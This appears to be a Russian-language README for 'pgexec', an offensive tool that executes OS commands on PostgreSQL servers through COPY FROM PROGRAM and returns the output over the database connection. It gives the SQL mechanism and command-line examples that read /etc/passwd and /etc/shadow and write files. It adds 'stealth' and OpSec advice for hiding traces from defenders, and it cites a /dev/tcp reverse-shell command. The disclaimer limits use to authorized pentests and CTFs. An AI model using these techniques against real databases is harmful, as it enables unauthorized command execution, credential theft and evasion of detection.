# pgexec — выполнение команд ОС через PostgreSQL `COPY ... FROM PROGRAM`

Инструмент для Kali Linux (и любого Linux с Python 3): выполняет команды ОС на
узле, где работает PostgreSQL, когда до самого узла **нет прямого сетевого
доступа** и reverse-shell поднять не получается, но есть рабочее подключение к
БД (напрямую или через пивот/SSH-туннель).

Команда выполняется на стороне сервера БД от ОС-пользователя, под которым
работает PostgreSQL (обычно `postgres`), а stdout/stderr читается обратно **по
тому же соединению** — никакого обратного канала не требуется.

> ⚠️ Использовать **только** с письменным разрешением на тестируемую
> инфраструктуру / в CTF. Автор не несёт ответственности за неправомерное
> использование.

---

## Проблема и решение

Классическая схема эксплуатации PostgreSQL `COPY FROM PROGRAM` подразумевает
reverse-shell: заставляем СУБД выполнить `bash -i >& /dev/tcp/...`. Но если
узел изолирован по сети (нет исходящих соединений, egress-фильтрация, DMZ без
доступа наружу), callback не вернётся.

`pgexec` вместо этого:

1. открывает одно обычное подключение к PostgreSQL (как `psql`);
2. для каждой команды выполняет `COPY <table> FROM PROGRAM '<cmd> 2>&1'`;
3. забирает вывод через `SELECT ... ORDER BY id`;
4. результат печатается в терминал оператора.

Таким образом весь «канал» укладывается в легитимный протокол PostgreSQL —
дополнительные сокеты/порты не открываются.

---

## Требования

- Kali / Linux, Python 3.8+
- `psycopg2` (обычно уже установлен; иначе `pip3 install psycopg2-binary`)
- Роль в PostgreSQL с правом:
  - PostgreSQL 9.3–10 — **суперюзер**;
  - PostgreSQL 11+ — **суперюзер** или **`pg_execute_server_program`**.

Проверить право можно через `--check`.

---

## Принцип работы

Под капотом выполняется следующее:

```sql
DROP TABLE IF EXISTS cmd_exec;
CREATE TABLE cmd_exec (id serial primary key, output text);
COPY cmd_exec (output) FROM PROGRAM '<command> 2>&1';
SELECT output FROM cmd_exec ORDER BY id;
```

- `COPY ... FROM PROGRAM` запускает команду через shell на сервере БД.
- Столбец `id` (serial) сохраняет порядок строк вывода.
- `2>&1` подмешивает stderr к stdout (можно отключить флагом
  `--stderr-separate`).

---

## Установка

```bash
cd tools/pgexec
chmod +x pgexec.py
```

Или без клонирования — просто скопировать `pgexec.py` на Kali.

---

## Использование

### Одна команда

```bash
./pgexec.py -H 10.10.10.5 -U postgres -W -c 'id; uname -a'

# через DSN
./pgexec.py 'postgresql://postgres:secret@10.10.10.5:5432/postgres' \
  -c 'cat /etc/passwd'

# через SSH-туннель (пивот)
ssh -L 5432:127.0.0.1:5432 user@pivot -N &
./pgexec.py -H 127.0.0.1 -U postgres -W -c 'ip a'
```

### Интерактивный режим (по умолчанию, без `-c`)

```bash
./pgexec.py -H 10.10.10.5 -U postgres -W
./pgexec.py 'postgresql://postgres:secret@10.10.10.5:5432/postgres'
```

```text
==========================================================
pgexec v1.0.0 — PostgreSQL COPY FROM PROGRAM exec
  host: 10.10.10.5:5432  db: postgres  user: postgres
  table: cmd_exec
  команды выполняются от ОС-пользователя сервера PostgreSQL
==========================================================
pgexec(cmd_exec)> id; whoami
uid=26(postgres) gid=26(postgres) groups=26(postgres)
postgres
pgexec(cmd_exec)> ls -la /tmp
...
pgexec(cmd_exec)> cat /etc/shadow 2>&1
```

### Проверка привилегий

```bash
./pgexec.py -H 10.10.10.5 -U postgres -W --check
```

### Стелс-режим

```bash
# случайное имя временной таблицы (не cmd_exec)
./pgexec.py -H 10.10.10.5 -U postgres -W --random-table
```

### Таймаут команд

```bash
# каждая команда оборачивается в timeout 30 sh -c '...'
./pgexec.py -H 10.10.10.5 -U postgres -W --timeout 30
```

---

## Опции командной строки

| Опция | Назначение |
|-------|------------|
| `dsn` | Строка подключения `postgresql://user:pass@host:port/db` |
| `-H, --host` | Хост PostgreSQL |
| `-p, --port` | Порт (по умолчанию `5432`) |
| `-U, --user` | Пользователь БД |
| `-W, --password` | Пароль; без значения — спросит интерактивно. Также читает `PGPASSWORD` / `.pgpass` |
| `-d, --dbname` | База данных (по умолчанию `postgres`) |
| `--sslmode` | `prefer` / `require` / `disable` |
| `--connect-timeout` | Таймаут подключения, сек (по умолчанию `10`) |
| `-c, --command` | Выполнить одну команду и выйти |
| `-t, --table` | Имя временной таблицы (по умолчанию `cmd_exec`) |
| `--random-table` | Случайное имя временной таблицы (стелс) |
| `--timeout` | Обернуть команду в GNU `timeout <сек>` |
| `--stderr-separate` | Не подмешивать stderr к stdout |
| `--check` | Проверить подключение и право `COPY FROM PROGRAM`, затем выйти |
| `--no-banner` | Не печатать баннер |
| `--no-color` | Отключить ANSI-цвета |

---

## Встроенные команды интерактивного режима

| Команда | Назначение |
|---------|------------|
| `help`, `?` | Справка |
| `exit`, `quit`, `\q` | Выход |
| `clear`, `recreate` | Пересоздать временную таблицу |
| `reconnect` | Переподключиться к БД |
| `timeout <сек>\|off` | Лимит на выполнение команд (`timeout 30`, `timeout off`) |
| `table <имя>` | Сменить имя временной таблицы |
| `stderr on\|off` | Подмешивать stderr к выводу (по умолчанию `on`) |

Всё остальное трактуется как команда ОС и выполняется через
`COPY ... FROM PROGRAM`.

---

## OpSec / детект

Что остаётся на сервере БД:

- временная таблица `<table>` (по умолчанию `cmd_exec`) в выбранной БД;
- записи в логе PostgreSQL (в зависимости от `log_statement` — сами SQL-запросы
  с телом команды);
- запускаемые процессы от имени ОС-пользователя `postgres`.

Рекомендации:

- используйте `--random-table`, чтобы не светить `cmd_exec`;
- для длительной работы меняйте имя таблицы командой `table <новое_имя>`;
- после завершения удалите таблицу: `DROP TABLE IF EXISTS <table>;` (или
  `clear` + выйти — таблица останется, поэтому лучше удалить вручную);
- помните, что команды и их вывод могут попадать в `postgresql.log`.

---

## Ограничения / диагностика

- Команды выполняются от пользователя ОС, под которым работает PostgreSQL
  (часто `postgres`, не `root`).
- `permission denied` / `must be superuser` — у роли нет права
  `pg_execute_server_program` (PG 11+) или она не суперюзер (PG ≤10).
- На managed-сервисах (RDS / Aurora / Cloud SQL) `COPY ... FROM PROGRAM`
  обычно запрещён.
- Пустой вывод команды показывается как `(пустой вывод)`.
- Длинные или интерактивные команды могут блокировать соединение — используйте
  `--timeout` или `timeout <сек>` в интерактиве.

---

## Примеры под разные кейсы

```bash
# сбор фактов
./pgexec.py -H db.corp.local -U postgres -W -c 'hostname; ip a; ss -lntp'

# чтение файлов, доступных пользователю postgres
./pgexec.py -H db.corp.local -U postgres -W -c 'cat /etc/passwd'

# запись файла (если права позволяют)
./pgexec.py -H db.corp.local -U postgres -W -c 'echo test > /tmp/pwned.txt'

# выполнение цепочки команд
./pgexec.py -H db.corp.local -U postgres -W -c 'cd /tmp && ls -la && whoami'
```

---

## Лицензия / Disclaimer

Использовать только в рамках authorized red team / internal pentest / CTF.
Автор не несёт ответственности за неправомерное использование.
